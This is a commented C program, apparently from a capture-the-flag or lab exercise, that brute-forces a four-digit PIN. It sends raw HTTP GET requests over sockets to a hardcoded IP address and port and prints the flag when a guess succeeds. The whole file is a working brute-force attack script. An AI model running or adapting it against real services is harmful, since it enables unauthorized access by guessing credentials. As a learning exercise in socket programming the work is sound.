// Learning project to be able to manipulate ports directly, and send HTTP requests manually generating the requests

#include <stdio.h> // std input / output library
#include <stdlib.h> // Standard library for malloc, and exit statuses
#include <sys/socket.h> // Socket API library, for socket creation, connection, sending, recv data
#include <strings.h> // String manipulation library memset() to clear memory structs and strlen()
#include <arpa/inet.h> // Internet operations library needed for ip conversion
#include <unistd.h> // Needed for POSIX system calls like close()
#include <string.h> // Standard string manip functions

// Used to hold the network data temporarily
#define BUFFER_SIZE 4096
#define SERVER_PORT 32556
#define SERVER_IP "154.57.164.73"

// Function that will brute force the pin and return the flag
int main() {

    // Defining target network Address
    // sockaddr_in struct holds the internet family, port, and IP data.
    struct sockaddr_in server_addr;
    // Setting the struct to zero values to avoid garbage values
    memset(&server_addr, 0, sizeof(server_addr));

    // set to IPV4 address family
    server_addr.sin_family = AF_INET;
    // add the port to the struct in the specific format the wireless card expects
    server_addr.sin_port = htons(SERVER_PORT);

        // Converting IP Address to correct binary format where AF_INET is IPv4
    if (inet_pton(AF_INET, SERVER_IP, &server_addr.sin_addr) <= 0) {
        perror("Invalid address / Address not supporter");
        return 1;
    }

    // Make the HTTP GET requests 

    char http_request[512];
    for (int i = 0; i <= 9999; i++) {
        if (i % 100 == 0) {
            printf("Tried %d times, now at pin %04d \n", i + 1, i);
        }

        //Create a Socket Descriptor (In unix sockets are treated as files)
        // Where socket() is the function that creates the endpoint
        // - AF_INET: Specifies IPv4
        // - SOCK_STREAM Specifies Reliable stream of data which typically uses TCP
        // - IPPROTO_TCP Specifies TCP
        int sock = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);

        // Error handling, we must check for it, happens if socket() returns -1
        if (sock < 0) {
            perror("Socket creation failed");
            return 1;
        }

        // Start the TCP connection
        if (connect(sock, (struct sockaddr *)&server_addr, sizeof(server_addr)) < 0) {
            perror("Connection failed");
            close(sock);
            return 1;
        }

        int result = snprintf(http_request, sizeof(http_request),
            "GET /pin?pin=%04d HTTP/1.1\r\n"
            "Host: %s\r\n"
            "User-Agent: C-Socket-Client/1.0\r\n"
            "Connection: close\r\n" // Tells the http server to close the tcp connection
            "\r\n", // Marks the end of the HTTP request
            i, SERVER_IP);
        
        if (result >= ((int)sizeof(http_request))) {
            perror("Requested HTTP buffer to small\n");
            return 1;
        }
        
        // lets send the requests where sock is the socket open and connected
        // http request is the http request we made
        // 0 means standard transmission
        if (send(sock, http_request, strlen(http_request), 0) < 0) {
            perror("Send failed");
            close(sock);
            return 1;
        }
        
        // Receiving and filtering of the incoming packets
        ssize_t bytes_received;
        long content_length = -1;
        char *body_data = NULL;
        int http_status_code = 0;
        char current_char;
        char header_line[BUFFER_SIZE];
        int line_index = 0;
        int status_parsed = 0;

        while (recv(sock, &current_char, 1, 0) > 0) {
            if (line_index < BUFFER_SIZE - 1) {
                header_line[line_index++] = current_char;
            }

            // check for the end of a header line
            if (current_char == '\n') {
                header_line[line_index] = '\0';

                // Check if we hit the end of the actual HTTP Header response
                if (strcmp(header_line, "\r\n") == 0 || strcmp(header_line, "\n") == 0) {
                    break; // headers a re finnished
                }

                // Extract the HTTP Status code
                if (!status_parsed) {
                    sscanf(header_line, "%*s %d", &http_status_code);
                    status_parsed = 1;
                }

                // Extract the Content-Length parameter
                if (strncasecmp(header_line, "Content-Length:", 15) == 0) {
                    sscanf(header_line + 15, "%ld", &content_length);
                }

                //Reset index for next line:
                line_index = 0;
            }
        }
        if (content_length < 0) {
            perror("No content length header?");
            close(sock);
            return 1;
        }
        // Response Body extraction
        // Allocating exactly enough heap memory for the body plus one extra byte
        body_data = (char *)malloc(content_length + 1);
        if (body_data == NULL) {
            perror("failed to malloc memory for the HTTP body");
            close(sock);
            return 1;
        }
        unsigned int total_bytes_read = 0;
        // We will now based on the given content_length iterate through the response body
        while (total_bytes_read < content_length) {
            unsigned int remaining = content_length - total_bytes_read;
            unsigned int limit = (remaining > BUFFER_SIZE) ? BUFFER_SIZE : remaining;
            
            bytes_received = recv(sock, body_data + total_bytes_read, limit, 0);
            if (bytes_received <= 0) {
                perror("Connection dropped during body reading");
                close(sock);
                return 1;
            }
            total_bytes_read += bytes_received;
        }
        body_data[total_bytes_read] = '\0';
        //Print out the results summary:
        if (http_status_code == 200) {
            printf("Code : %d Content Length : %ld Correct Pin : %04d \n", http_status_code, content_length, i);
            printf("Flag: %s \n", body_data);
            free(body_data);
            close(sock);
            return 0;
        }
        free(body_data);
        close(sock);
    }
    return 0;
}